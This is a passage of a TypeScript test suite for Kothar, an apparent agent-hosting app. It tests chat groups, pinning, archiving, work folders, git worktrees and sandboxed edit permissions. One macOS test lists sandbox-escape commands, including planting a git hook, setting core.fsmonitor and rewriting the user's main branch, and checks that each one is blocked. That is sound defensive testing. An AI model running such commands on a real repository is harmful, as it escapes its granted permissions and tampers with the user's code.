    expect(places(t.core)).toEqual({ '*': ['D'], Work: ['B'], '': ['A', 'C'] })
    expect(info(t.core, d.id).group).toBe(work.id)
    t.handle({ type: 'chat.move', chatId: d.id, pinned: false, index: 0 })
    expect(places(t.core)).toEqual({ Work: ['D', 'B'], '': ['A', 'C'] })
    // Out of a group.
    t.handle({ type: 'chat.move', chatId: d.id, pinned: false, index: 1, group: null })
    expect(places(t.core)).toEqual({ Work: ['B'], '': ['A', 'D', 'C'] })
    expect(JSON.parse(readFileSync(chatFile(t, d.id), 'utf8'))).not.toHaveProperty('group')
    t.handle({ type: 'chat.move', chatId: c.id, pinned: false, index: 5, group: work.id })
    t.core.close()

    const reopened = setup(textScript, t.garage)
    expect(groupIds(reopened.core)).toEqual(['Fun', 'Work'])
    expect(places(reopened.core)).toEqual({ Work: ['B', 'C'], '': ['A', 'D'] })
    // Deleting a group keeps its spaces, below the ungrouped ones in their order.
    reopened.handle({ type: 'group.delete', groupId: work.id })
    expect(groupIds(reopened.core)).toEqual(['Fun'])
    expect(places(reopened.core)).toEqual({ '': ['A', 'D', 'B', 'C'] })
    expect(reopened.core.chats().filter((x) => x.group)).toEqual([])
    expect(reopened.core.chats().filter((x) => !x.extension)).toHaveLength(4)
  })

  it('brings groups back after groups.json is damaged, keeping the damaged file aside', () => {
    const t = setup(textScript)
    // Alone in its group, each space's order is 0 and the newer one comes first, so no two may share a millisecond
    // (they did on a fast run, and the restored groups then came back in the order of their random ids).
    const made = (name: string) => {
      const chat = createChat(t, { name })
      for (const at = Date.now(); Date.now() === at; );
      return chat
    }
    const [a, b, c] = ['A', 'B', 'C'].map(made) as ChatState[] as [ChatState, ChatState, ChatState]
    for (const [i, x] of [a, b, c].entries()) t.handle({ type: 'chat.move', chatId: x.id, pinned: false, index: i })
    t.handle({ type: 'group.create', name: 'Work', chatId: b.id })
    t.handle({ type: 'group.create', name: 'Play', chatId: a.id })
    const [work, play] = t.core.groups() as [SpaceGroup, SpaceGroup]
    t.core.close()
    const file = join(t.garage, 'groups.json')
    const damaged = readFileSync(file, 'utf8').slice(0, 30)
    writeFileSync(file, damaged)

    const reopened = setup(textScript, t.garage)
    // Each group comes back under its own id, in sidebar order, for the user to rename; its spaces stay in it.
    expect(reopened.core.groups()).toEqual([
      { id: work.id, name: 'Restored group' },
      { id: play.id, name: 'Restored group 2' },
    ])
    expect(reopened.core.chats().find((x) => x.id === b.id)?.group).toBe(work.id)
    expect(readdirSync(t.garage).filter((f) => f.startsWith('groups.json.damaged-')).map((f) => readFileSync(join(t.garage, f), 'utf8'))).toEqual([damaged])
    // A new group goes beside them rather than over them.
    reopened.handle({ type: 'group.create', name: 'New' })
    expect(reopened.core.groups().map((g) => g.name)).toEqual(['Restored group', 'Restored group 2', 'New'])
  })

  describe('Unpin puts a space back where it was before it was pinned', () => {
    // Five spaces A-E in that order, ungrouped.
    const five = () => {
      const t = setup(textScript)
      const spaces = ['A', 'B', 'C', 'D', 'E'].map((name) => createChat(t, { name }))
      spaces.forEach((x, i) => t.handle({ type: 'chat.move', chatId: x.id, pinned: false, index: i }))
      const id = (name: string) => spaces.find((x) => x.name === name)!.id
      return { t, id }
    }
    // Spaces in each place ('*' for Pinned, a group's name, or '' for none), in order.
    const places = (core: Core) => {
      const out: Record<string, string[]> = {}
      for (const x of core.chats().filter((x) => !x.extension && !x.parentId && !x.archived).sort(bySpaceOrder)) {
        const group = x.pinned ? '*' : (core.groups().find((g) => g.id === x.group)?.name ?? '')
        ;(out[group] ??= []).push(x.name)
      }
      return out
    }
    const pin = (t: ReturnType<typeof setup>, chatId: string) => t.handle({ type: 'chat.move', chatId, pinned: true, index: 0 })
    const unpin = (t: ReturnType<typeof setup>, chatId: string) => t.handle({ type: 'chat.move', chatId, pinned: false })

    it('restores its index, even after the others are reordered', () => {
      const { t, id } = five()
      pin(t, id('C'))
      expect(places(t.core)).toEqual({ '*': ['C'], '': ['A', 'B', 'D', 'E'] })
      // Moved while C is pinned: C still goes back below B.
      t.handle({ type: 'chat.move', chatId: id('E'), pinned: false, index: 0 })
      unpin(t, id('C'))
      expect(places(t.core)).toEqual({ '': ['E', 'A', 'B', 'C', 'D'] })
      expect(t.core.chats().find((x) => x.id === id('C'))).not.toHaveProperty('unpinTo')
    })

    it('restores it into its old group', () => {
      const { t, id } = five()
      t.handle({ type: 'group.create', name: 'Work', chatId: id('B') })
      const work = t.core.groups()[0]!.id
      t.handle({ type: 'chat.move', chatId: id('C'), pinned: false, index: 1, group: work })
      t.handle({ type: 'chat.move', chatId: id('D'), pinned: false, index: 2, group: work })
      expect(places(t.core)).toEqual({ Work: ['B', 'C', 'D'], '': ['A', 'E'] })
      pin(t, id('C'))
      unpin(t, id('C'))
      expect(places(t.core)).toEqual({ Work: ['B', 'C', 'D'], '': ['A', 'E'] })
    })

    it('goes next to the nearest neighbour left when its own was deleted', () => {
      const { t, id } = five()
      pin(t, id('C'))
      t.handle({ type: 'chat.delete', chatId: id('B') })
      unpin(t, id('C'))
      expect(places(t.core)).toEqual({ '': ['A', 'C', 'D', 'E'] })
      // With every neighbour gone, it takes its old index.
      pin(t, id('C'))
      for (const name of ['A', 'D', 'E']) t.handle({ type: 'chat.delete', chatId: id(name) })
      const f = createChat(t, { name: 'F' })
      t.handle({ type: 'chat.move', chatId: f.id, pinned: false, index: 0 })
      unpin(t, id('C'))
      expect(places(t.core)).toEqual({ '': ['F', 'C'] })
    })

    it('goes out of any group when its group was deleted while it was pinned', () => {
      const { t, id } = five()
      t.handle({ type: 'group.create', name: 'Work', chatId: id('B') })
      const work = t.core.groups()[0]!.id
      t.handle({ type: 'chat.move', chatId: id('C'), pinned: false, index: 1, group: work })
      pin(t, id('C'))
      t.handle({ type: 'group.delete', groupId: work })
      expect(places(t.core)).toEqual({ '*': ['C'], '': ['A', 'D', 'E', 'B'] })
      unpin(t, id('C'))
      expect(places(t.core)).toEqual({ '': ['A', 'D', 'E', 'B', 'C'] })
      expect(t.core.chats().find((x) => x.id === id('C'))).not.toHaveProperty('group')
    })

    it('keeps the spot across a restart, in chat.json', () => {
      const { t, id } = five()
      pin(t, id('D'))
      expect(JSON.parse(readFileSync(chatFile(t, id('D')), 'utf8')).unpinTo).toEqual({
        above: [id('C'), id('B'), id('A')],
        below: [id('E')],
        index: 3,
      })
      t.core.close()
      const reopened = setup(textScript, t.garage)
      unpin(reopened, id('D'))
      expect(places(reopened.core)).toEqual({ '': ['A', 'B', 'C', 'D', 'E'] })
      expect(JSON.parse(readFileSync(chatFile(reopened, id('D')), 'utf8'))).not.toHaveProperty('unpinTo')
    })

    it('puts a space pinned before spots were kept at the top, as before', () => {
      const { t, id } = five()
      pin(t, id('D'))
      t.core.close()
      const file = chatFile(t, id('D'))
      const legacy = JSON.parse(readFileSync(file, 'utf8'))
      delete legacy.unpinTo
      writeFileSync(file, JSON.stringify(legacy))
      const reopened = setup(textScript, t.garage)
      unpin(reopened, id('D'))
      expect(places(reopened.core)).toEqual({ '': ['D', 'A', 'B', 'C', 'E'] })
    })

    it('honours a drop out of Pinned at a place the user picks, and refuses a move with no place', () => {
      const { t, id } = five()
      pin(t, id('C'))
      t.handle({ type: 'chat.move', chatId: id('C'), pinned: false, index: 4 })
      expect(places(t.core)).toEqual({ '': ['A', 'B', 'D', 'E', 'C'] })
      expect(t.core.chats().find((x) => x.id === id('C'))).not.toHaveProperty('unpinTo')
      expect(() => t.handle({ type: 'chat.move', chatId: id('A'), pinned: false })).toThrow(/number/)
      expect(() => t.handle({ type: 'chat.move', chatId: id('A'), pinned: true })).toThrow(/number/)
    })
  })

  it('archives a chat, keeping its log, and refuses to run it until unarchived', async () => {
    const t = setup(textScript)
    const chat = createChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    t.handle({ type: 'chat.create', name: 'Another' })
    t.handle({ type: 'chat.archive', chatId: chat.id, archived: true })
    expect(t.messages.at(-1)).toEqual({ type: 'chat.updated', chat: { ...infoOf(t.core, chat.id), archived: true } })
    expect(() => t.handle({ type: 'chat.send', chatId: chat.id, text: 'again' })).toThrow(/archived/)
    t.core.close()

    const reopened = setup(textScript, t.garage)
    expect(chatOf(reopened.core, chat.id)).toMatchObject({ archived: true })
    expect(entriesOf(reopened.core, chat.id)).toHaveLength(4)
    reopened.handle({ type: 'chat.archive', chatId: chat.id, archived: false })
    reopened.handle({ type: 'chat.send', chatId: chat.id, text: 'again' })
    expect(reopened.calls).toHaveLength(1)
  })

  it('never archives or deletes the last active space, which a subagent or an archived space doesn’t stand in for', async () => {
    const t = setup(textScript)
    const old = createChat(t, { name: 'Old' })
    const only = createChat(t, { name: 'Only' })
    t.handle({ type: 'chat.archive', chatId: old.id, archived: true })
    expect(() => t.handle({ type: 'chat.archive', chatId: only.id, archived: true })).toThrow(/only active space/)
    expect(() => t.handle({ type: 'chat.delete', chatId: only.id })).toThrow(/only active space/)
    expect(existsSync(join(t.garage, 'chats', only.id, 'chat.json'))).toBe(true)
    // Unarchived, the other one is enough.
    t.handle({ type: 'chat.archive', chatId: old.id, archived: false })
    t.handle({ type: 'chat.delete', chatId: only.id })
    expect(() => t.handle({ type: 'chat.delete', chatId: old.id })).toThrow(/only active space/)
    expect(t.core.chats().filter((c) => !c.extension).map((c) => c.id)).toEqual([old.id])
  })

  it("deletes a chat's Kothar data but never its folders, and not while it runs", async () => {
    const t = setup(permissionScript)
    const dir = tempDir()
    writeFileSync(join(dir, 'keep.txt'), 'mine')
    writeFileSync(join(dir, 'AGENTS.md'), 'REPO RULES')
    const chat = folderChat(t, dir)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    expect(() => t.handle({ type: 'chat.delete', chatId: chat.id })).toThrow(/Stop/)
    expect(() => t.handle({ type: 'chat.archive', chatId: chat.id, archived: true })).toThrow(/Stop/)
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    await until(() => statusOf(t.core, chat.id) === 'idle')

    t.handle({ type: 'chat.create', name: 'Another' })
    t.handle({ type: 'chat.delete', chatId: chat.id })
    expect(t.messages.at(-1)).toEqual({ type: 'chat.removed', chatId: chat.id })
    expect(existsSync(join(t.garage, 'chats', chat.id))).toBe(false)
    expect(chatOf(t.core, chat.id)).toBeUndefined()
    expect(existsSync(join(t.garage, 'chats', 'main'))).toBe(true)
    expect(readFileSync(join(dir, 'keep.txt'), 'utf8')).toBe('mine')
    expect(readFileSync(join(dir, 'AGENTS.md'), 'utf8')).toBe('REPO RULES')
    expect(() => t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })).toThrow(/Unknown chat/)
  })

  it('ignores an old projects folder, and loads an old Workshop subchat as a named chat', () => {
    const garage = tempDir()
    const projectDir = join(garage, 'projects', 'old')
    mkdirSync(join(projectDir, 'chats', 'main'), { recursive: true })
    writeFileSync(join(projectDir, 'project.json'), JSON.stringify({ id: 'old', name: 'old', path: tempDir() }))
    mkdirSync(join(garage, 'chats', 'abcd0123'), { recursive: true })
    const old = { id: 'abcd0123', title: 'Old subchat', engine: 'fake', archived: false, createdAt: at }
    writeFileSync(join(garage, 'chats', 'abcd0123', 'chat.json'), JSON.stringify(old))
    const t = setup(textScript, garage)

    expect(t.core.chats().map((c) => c.id)).toEqual(['main', 'abcd0123'])
    expect(chatOf(t.core, 'abcd0123')).toMatchObject({ name: 'Old subchat', folders: [], files: [] })
    expect(chatOf(t.core, 'abcd0123')).not.toHaveProperty('title')
    expect(existsSync(join(projectDir, 'project.json'))).toBe(true)
  })
})

describe('work folder', () => {
  const workOf = (t: { garage: string }) => join(t.garage, 'work')
  const sessionOf = async (t: ReturnType<typeof setup>, chatId: string) => {
    t.handle({ type: 'chat.send', chatId, text: 'hi' })
    await until(() => settled(t.core, chatId))
    return t.calls.at(-1)!.options
  }
  const saveWorker = (garage: string, id: string, parentId: string) => {
    mkdirSync(join(garage, 'chats', id), { recursive: true })
    const saved = { id, name: id, parentId, worker: true, engine: 'fake', archived: false, createdAt: at }
    writeFileSync(join(garage, 'chats', id, 'chat.json'), JSON.stringify(saved))
  }

  it('refuses to run any chat until a work folder is chosen', () => {
    const garage = tempDir()
    const { adapter, calls } = recording(createFakeAdapter(textScript, 0))
    const core = openCore({
      garage,
      adapters: [adapter],
      defaultEngine: 'fake',
      machine: sandboxingMachine,
      extensions: [mainExtension],
    })
    cores.push(core)
    core.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true }, () => {})
    expect(core.workFolder()).toMatchObject({ defaultPath: join(garage, 'work'), canSandbox: true })
    expect(core.workFolder().path).toBeUndefined()
    const send = () => core.handle({ type: 'chat.send', chatId: 'main', text: 'hi' }, () => {})
    expect(send).toThrow('Choose a work folder first')
    expect(calls).toHaveLength(0)
    expect(entriesOf(core, 'main')).toEqual([])
  })

  it('makes the chosen folder, saves it and tells every client', () => {
    const t = setup(textScript)
    expect(t.core.workFolder()).toMatchObject({ path: workOf(t), defaultPath: workOf(t), canSandbox: true })
    const chosen = join(tempDir(), 'deep', 'work')
    t.handle({ type: 'workFolder.set', path: chosen })
    expect(statSync(chosen).isDirectory()).toBe(true)
    expect(t.core.workFolder()).toMatchObject({ path: chosen, defaultPath: workOf(t), canSandbox: true })
    expect(t.messages.at(-1)).toEqual({ type: 'workFolder.updated', workFolder: t.core.workFolder() })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).workFolder).toBe(chosen)
  })

  it('refuses a folder that would let agents write the garage, the home folder or the whole disk', () => {
    const t = setup(textScript)
    const file = join(tempDir(), 'file.txt')
    writeFileSync(file, '')
    const refused = ['/', homedir(), t.garage, dirname(t.garage), join(t.garage, 'chats'), 'relative/work', file]
    for (const path of refused) expect(() => t.handle({ type: 'workFolder.set', path })).toThrow()
    // A name alone says how to write it, and ~ is taken (the next test).
    expect(() => t.handle({ type: 'workFolder.set', path: 'garden' })).toThrow("Use the folder's full path, like ~/Documents/garden")
    expect(t.core.workFolder().path).toBe(workOf(t))
  })

  it("uses the home folder and clock it's given: ~ means that folder, which can't be the work folder, and times come from the clock", () => {
    const home = tempDir()
    mkdirSync(join(home, 'app'))
    const garage = tempDir()
    const core = openCore({
      garage,
      adapters: [createFakeAdapter(textScript, 0)],
      defaultEngine: 'fake',
      machine: sandboxingMachine,
      extensions: [],
      home,
      now: () => new Date('2030-01-02T03:04:05.000Z'),
    })
    cores.push(core)
    const messages: CoreMessage[] = []
    core.onMessage((m) => messages.push(m))
    const handle = (m: Parameters<Core['handle']>[0]) => core.handle(m, () => {})
    handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true })
    expect(() => handle({ type: 'workFolder.set', path: home })).toThrow("can't be the work folder")
    expect(() => handle({ type: 'workFolder.set', path: '~' })).toThrow("can't be the work folder")
    handle({ type: 'chat.create', name: 'App', folders: ['~/app'] })
    const added = messages.findLast((m) => m.type === 'chat.added')
    if (added?.type !== 'chat.added') throw new Error('no chat.added')
    expect(added.chat).toMatchObject({ folders: [join(home, 'app')], createdAt: '2030-01-02T03:04:05.000Z' })
  })

  it('runs each space in its own folder there, made at its first message and kept, and lets it write there and in its folders', async () => {
    const t = setup(textScript)
    const repo = tempDir()
    const chat = createChat(t, { name: 'App', folders: [repo] })
    expect(chat).not.toHaveProperty('workDir')
    const dir = join(workOf(t), chat.id)
    expect(existsSync(dir)).toBe(false)
    expect(await sessionOf(t, chat.id)).toMatchObject({
      cwd: dir,
      extraDirs: [repo],
      sandbox: { writable: [dir, repo], tmpDir: join(dir, '.tmp') },
    })
    expect(statSync(dir).isDirectory()).toBe(true)
    expect(chatOf(t.core, chat.id)?.workDir).toBe(dir)
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8')).workDir).toBe(dir)
    expect(t.calls.at(-1)?.options.instructions).toContain(`${WRITE_RULES}\nYour work folder: ${dir}`)

    const moved = join(tempDir(), 'elsewhere')
    t.handle({ type: 'workFolder.set', path: moved })
    expect((await sessionOf(t, chat.id)).cwd).toBe(dir)
    const later = createChat(t, { name: 'Later' })
    expect((await sessionOf(t, later.id)).cwd).toBe(join(moved, later.id))
  })

  it("runs an extension's chat and its subagents in <work>/scratch, and a space's subagents in the space's folder", async () => {
    const first = setup(textScript)
    const space = createChat(first, { name: 'Space' })
    first.core.close()
    saveWorker(first.garage, 'homesub', 'main')
    saveWorker(first.garage, 'spacesub', space.id)
    const t = setup(textScript, first.garage)
    const scratch = join(workOf(t), 'scratch')
    for (const [chatId, dir] of [['main', scratch], ['homesub', scratch], ['spacesub', join(workOf(t), space.id)]]) {
      expect(await sessionOf(t, chatId!)).toMatchObject({ cwd: dir, sandbox: { writable: [dir] } })
    }
    expect(chatOf(t.core, 'main')).not.toHaveProperty('workDir')
    expect(chatOf(t.core, 'spacesub')).toBeUndefined()
    expect(chatOf(t.core, space.id)?.workDir).toBe(join(workOf(t), space.id))
  })

  it('on a machine that cannot sandbox, runs a chat only with edits anywhere on, and then unsandboxed', async () => {
    const t = setup(textScript)
    t.core.close()
    const { adapter, calls } = recording(createFakeAdapter(textScript, 0))
    const machine = { ...localMachine, canSandbox: false }
    const core = openCore({ garage: t.garage, adapters: [adapter], defaultEngine: 'fake', machine, extensions: [mainExtension] })
    cores.push(core)
    expect(core.workFolder().canSandbox).toBe(false)
    core.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true }, () => {})
    const send = () => core.handle({ type: 'chat.send', chatId: 'main', text: 'hi' }, () => {})
    expect(send).toThrow(/can't sandbox engines.*Pick Allow all from the shield/)
    expect(entriesOf(core, 'main')).toEqual([])
    core.handle({ type: 'permission.setDefault', name: 'editAnywhere', enabled: true }, () => {})
    core.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere', enabled: false }, () => {})
    expect(send).toThrow(/can't sandbox engines.*Pick Allow all from the shield/)
    core.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere', enabled: true }, () => {})
    send()
    await until(() => statusOf(core, 'main') === 'idle')
    expect(calls[0]?.options.cwd).toBe(join(workOf(t), 'scratch'))
    expect(calls[0]?.options).not.toHaveProperty('sandbox')
    expect(calls[0]?.options.instructions).not.toContain(WRITE_RULES)
  })
})

describe('worktrees', () => {
  const git = (dir: string, ...args: string[]) =>
    execFileSync('git', ['-C', dir, '-c', 'user.name=Test', '-c', 'user.email=test@example.com', ...args], {
      encoding: 'utf8',
    }).trim()
  const gitRepo = (dir = tempDir()) => {
    mkdirSync(dir, { recursive: true })
    git(dir, 'init', '-q', '-b', 'main')
    writeFileSync(join(dir, 'README.md'), 'committed\n')
    git(dir, 'add', '-A')
    git(dir, 'commit', '-q', '-m', 'first')
    return dir
  }
  const branchesOf = (repo: string) => git(repo, 'for-each-ref', '--format=%(refname:short)', 'refs/heads/').split('\n')
  const sessionOf = async (t: ReturnType<typeof setup>, chatId: string) => {
    const before = t.calls.length
    t.handle({ type: 'chat.send', chatId, text: 'hi' })
    await until(() => statusOf(t.core, chatId) === 'idle')
    return t.calls.slice(before).at(-1)?.options
  }

  it('checks each git folder out in the space folder on a new branch from its last commit, and works there', async () => {
    const t = setup(textScript)
    const repo = gitRepo()
    writeFileSync(join(repo, 'README.md'), 'not committed\n')
    const chat = createChat(t, { name: 'Fix the Login!', folders: [repo] })
    const dir = join(t.garage, 'work', chat.id)
    const tree = join(dir, basename(repo))
    const branch = 'kothar/fix-the-login'

    const options = await sessionOf(t, chat.id)
    expect(options).toMatchObject({ cwd: tree, extraDirs: [dir] })
    expect(readFileSync(join(tree, 'README.md'), 'utf8')).toBe('committed\n')
    expect(git(tree, 'branch', '--show-current')).toBe(branch)
    // from: the branch the folder was on.
    expect(chatOf(t.core, chat.id)?.worktrees).toEqual({ [repo]: { path: tree, branch, from: 'main' } })
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8')).worktrees).toEqual({
      [repo]: { path: tree, branch, from: 'main' },
    })
    expect(options?.instructions).toContain(`${CHECKOUT_RULES}\n- ${repo}: ${tree} (branch ${branch})`)

    await sessionOf(t, chat.id)
    expect(branchesOf(repo)).toEqual(['kothar/fix-the-login', 'main'])
    rmSync(tree, { recursive: true })
    expect((await sessionOf(t, chat.id))?.cwd).toBe(tree)
    expect(git(tree, 'branch', '--show-current')).toBe(branch)
  })

  it("lets the session write its repo's objects and refs, but not hooks, config or a branch checked out elsewhere", async () => {
    const t = setup(textScript)
    const repo = gitRepo()
    const chat = createChat(t, { name: 'App', folders: [repo] })
    const dir = join(t.garage, 'work', chat.id)
    const gitDir = join(repo, '.git')
    expect((await sessionOf(t, chat.id))?.sandbox).toEqual({
      writable: [dir, ...['objects', 'refs', 'logs', 'worktrees', 'packed-refs*', 'FETCH_HEAD'].map((p) => join(gitDir, p))],
      readOnly: [join(gitDir, 'refs', 'heads', 'main'), join(gitDir, 'refs', 'heads', 'main.lock')],
      tmpDir: join(dir, '.tmp'),
    })
  })

  it.skipIf(process.platform !== 'darwin')(
    "lets an agent commit in its checkout but not touch the user's checkout, its branch or git hooks",
    async (context) => {
      needs(context, cantSandbox, cantWriteTmp)
      const t = setup(textScript)
      // Outside the per-user temp folder, which a sandbox leaves writable.
      const repo = gitRepo(realpathSync(mkdtempSync('/tmp/kothar-test-')))
      dirs.push(repo)
      const chat = createChat(t, { name: 'App', folders: [repo] })
      const options = (await sessionOf(t, chat.id))!
      const run = (command: string) =>
        localMachine.run('/bin/sh', ['-c', command], { cwd: options.cwd, sandbox: options.sandbox })
      const identity = '-c user.name=Agent -c user.email=agent@example.com'
      expect(await run(`echo change > README.md && git ${identity} commit -qam work`)).toMatchObject({ code: 0 })
      expect(git(repo, 'log', '-1', '--format=%s', 'kothar/app')).toBe('work')
      for (const escape of [
        `git update-ref refs/heads/main HEAD`,
        `git -C ${JSON.stringify(repo)} checkout -q -b other`,
        `echo x > ${JSON.stringify(join(repo, 'README.md'))}`,
        `echo x > ${JSON.stringify(join(repo, '.git', 'hooks', 'post-checkout'))}`,
        `git config core.fsmonitor true`,
      ]) {
        expect((await run(escape)).code, escape).not.toBe(0)
      }
      expect(git(repo, 'log', '-1', '--format=%s', 'main')).toBe('first')
      expect(git(repo, 'status', '--porcelain')).toBe('')
    },
  )

  it('picks a free branch and a free folder name', async () => {
    const t = setup(textScript)
    const repo = gitRepo()
    const twin = gitRepo(join(tempDir(), basename(repo)))
    const first = createChat(t, { name: 'App', folders: [repo] })
    const second = createChat(t, { name: 'App', folders: [repo, twin] })
    await sessionOf(t, first.id)
    await sessionOf(t, second.id)
    const dir = join(t.garage, 'work', second.id)
    expect(chatOf(t.core, second.id)?.worktrees).toEqual({
      [repo]: { path: join(dir, basename(repo)), branch: 'kothar/app-2', from: 'main' },
      [twin]: { path: join(dir, `${basename(repo)}-2`), branch: 'kothar/app', from: 'main' },
    })
  })

  it("ends the turn with git's error when a folder can't be checked out", async () => {
    const t = setup(textScript)
    const broken = tempDir()
    writeFileSync(join(broken, '.git'), `gitdir: ${join(broken, 'missing')}\n`)
    const chat = createChat(t, { name: 'App', folders: [broken] })
    expect(await sessionOf(t, chat.id)).toBeUndefined()
    const end = entriesOf(t.core, chat.id).at(-1)
    expect(end).toMatchObject({ type: 'turn.completed', error: expect.stringContaining(`Couldn't check out ${broken}`) })
  })

  it('uses a repo with no commits yet as a plain folder, and checks it out after its first commit', async () => {
    const t = setup(textScript)
    const empty = tempDir()
    git(empty, 'init', '-q', '-b', 'main')
    writeFileSync(join(empty, 'notes.md'), 'not committed\n')
    const chat = createChat(t, { name: 'App', folders: [empty] })
    t.handle({ type: 'context.get', chatId: chat.id })
    const reply = t.replies.findLast((m) => m.type === 'chat.context')
    const item = reply?.type === 'chat.context' ? reply.items.find((i) => i.path === empty) : undefined
    expect(item).toMatchObject({ mode: 'edit', unborn: true })
    expect(item).not.toHaveProperty('git')

    const options = await sessionOf(t, chat.id)
    expect(entriesOf(t.core, chat.id).at(-1)).not.toHaveProperty('error')
    expect(options?.cwd).toBe(join(t.garage, 'work', chat.id))
    expect(options?.extraDirs).toContain(empty)
    expect(options?.sandbox?.writable).toContain(empty)
    expect(options?.instructions).toContain(`${NO_COMMITS_RULES}\n- ${empty}`)
    expect(options?.instructions).toContain(`- ${empty}: Edit in place. Write in it directly.`)
    expect(options?.instructions).not.toContain(CHECKOUT_RULES)
    expect(chatOf(t.core, chat.id)?.worktrees).toBeUndefined()
    expect(git(empty, 'worktree', 'list')).not.toContain(t.garage)

    git(empty, 'add', '-A')
    git(empty, 'commit', '-q', '-m', 'first')
    const tree = join(t.garage, 'work', chat.id, basename(empty))
    const after = await sessionOf(t, chat.id)
    expect(after?.cwd).toBe(tree)
    expect(after?.instructions).toContain(`${CHECKOUT_RULES}\n- ${empty}: ${tree} (branch kothar/app)`)
    expect(after?.instructions).not.toContain(NO_COMMITS_RULES)
    expect(chatOf(t.core, chat.id)?.worktrees).toEqual({ [empty]: { path: tree, branch: 'kothar/app', from: 'main' } })
    expect(readFileSync(join(tree, 'notes.md'), 'utf8')).toBe('not committed\n')
  })

  it('ends the turn at once on Stop while a checkout is being made, and starts no engine', async () => {
    const slow: Machine = {
      ...sandboxingMachine,
      run: async (command, args, options) => {
        // real-time: a fake slow checkout; Stop comes synchronously before it ends
        if (args.includes('add')) await new Promise((resolve) => setTimeout(resolve, 100))
        return localMachine.run(command, args, options)
      },
    }
    const { adapter, calls } = recording(createFakeAdapter(textScript, 0))
    const garage = tempDir()
    const core = openCore({ garage, adapters: [adapter], defaultEngine: 'fake', machine: slow, extensions: [] })
    cores.push(core)
    const handle = (m: Parameters<Core['handle']>[0]) => core.handle(m, () => {})
    const t = { core, garage, messages: [] as CoreMessage[], replies: [] as CoreMessage[], handle }
    core.onMessage((m) => t.messages.push(m))
    core.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true }, () => {})
    core.handle({ type: 'workFolder.set', path: join(garage, 'work') }, () => {})
    const chat = createChat(t, { name: 'App', folders: [gitRepo()] })
    core.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' }, () => {})
    expect(statusOf(core, chat.id)).toBe('running')
    core.handle({ type: 'chat.interrupt', chatId: chat.id }, () => {})
    expect(statusOf(core, chat.id)).toBe('idle')
    expect(entriesOf(core, chat.id).at(-1)).toMatchObject({ type: 'turn.completed', error: 'Interrupted' })
    // real-time: absence check: no engine starts once the checkout ends
    await new Promise((resolve) => setTimeout(resolve, 300))
    expect(calls).toHaveLength(0)
    expect(statusOf(core, chat.id)).toBe('idle')
  })

  it('removes the checkouts and the space folder when the space is deleted, keeping the branch', async () => {
    const t = setup(textScript)
    const repo = gitRepo()
    const chat = createChat(t, { name: 'App', folders: [repo] })
    await sessionOf(t, chat.id)
    const dir = join(t.garage, 'work', chat.id)
    t.handle({ type: 'chat.create', name: 'Another' })
    t.handle({ type: 'chat.delete', chatId: chat.id })
    await until(() => !existsSync(dir))
    expect(git(repo, 'worktree', 'list', '--porcelain')).not.toContain(dir)
    expect(branchesOf(repo)).toEqual(['kothar/app', 'main'])
  })

})

describe('edits', () => {
  const editScript = (...paths: string[]): FakeStep[] => [
    ...paths.flatMap((path, i): FakeStep[] => {
      const call = { toolId: `e${i}`, name: 'Write', kind: 'edit' as const, summary: path, input: { file_path: path } }
      return [{ type: 'tool.started', ...call }, { type: 'permission', ...call, path, output: 'written' }]
    }),
    { type: 'text.completed', text: 'Done' },
  ]
  const run = async (garage: string, paths: string[]) => {
    const t = setup(editScript(...paths), garage)
    t.handle({ type: 'chat.send', chatId: 'main', text: 'edit' })
    await until(() => statusOf(t.core, 'main') !== 'running')
    return t
  }
  const resolved = (t: { core: Core }, chatId = 'main') =>
    entriesOf(t.core, chatId).flatMap((e) => (e.type === 'permission.resolved' ? [e] : []))
  const outputs = (t: { core: Core }) =>
    entriesOf(t.core, 'main').flatMap((e) => (e.type === 'tool.completed' ? [e.output] : []))

  it('allows an edit inside the work folder at once, logged as automatic, relative paths too', async () => {
    const garage = tempDir()
    const home = join(garage, 'work', 'scratch')
    const t = await run(garage, [join(home, 'src', 'a.ts'), 'notes.md'])
    expect(statusOf(t.core, 'main')).toBe('idle')
    expect(resolved(t).map((e) => [e.allow, e.auto])).toEqual([[true, true], [true, true]])
    expect(outputs(t)).toEqual(['written', 'written'])
    expect(t.messages.some((m) => m.type === 'chat.status' && m.status === 'waiting')).toBe(false)
  })

  it('denies an edit outside the work folder, through .. or a symlink too, and tells the engine why', async () => {
    const garage = tempDir()
    const home = join(garage, 'work', 'scratch')
    const outside = tempDir()
    mkdirSync(home, { recursive: true })
    symlinkSync(outside, join(home, 'link'))
    const t = await run(garage, [join(outside, 'a.ts'), join(home, '..', 'b.ts'), join(home, 'link', 'c.ts')])
    expect(statusOf(t.core, 'main')).toBe('idle')
    // outside: what the window says and offers instead of the agent's own instructions, which the engine still gets.
    expect(resolved(t).map((e) => [e.allow, e.auto, e.outside])).toEqual([[false, true, true], [false, true, true], [false, true, true]])
    for (const output of outputs(t)) expect(output).toContain(`Kothar lets this chat edit only inside ${home}`)
  })

  it('with edits anywhere on, runs a chat unsandboxed from its next message, where an edit outside asks', async () => {
    const garage = tempDir()
    const outside = join(tempDir(), 'a.ts')
    const t = setup(editScript(outside), garage)
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere', enabled: true })
    expect(t.messages.at(-1)).toEqual({ type: 'chat.updated', chat: expect.objectContaining({ editAnywhere: true }) })
    expect(JSON.parse(readFileSync(chatFile(t, 'main'), 'utf8')).editAnywhere).toBe(true)
    t.handle({ type: 'chat.send', chatId: 'main', text: 'edit' })
    await until(() => statusOf(t.core, 'main') === 'waiting')
    expect(t.calls[0]?.options).not.toHaveProperty('sandbox')
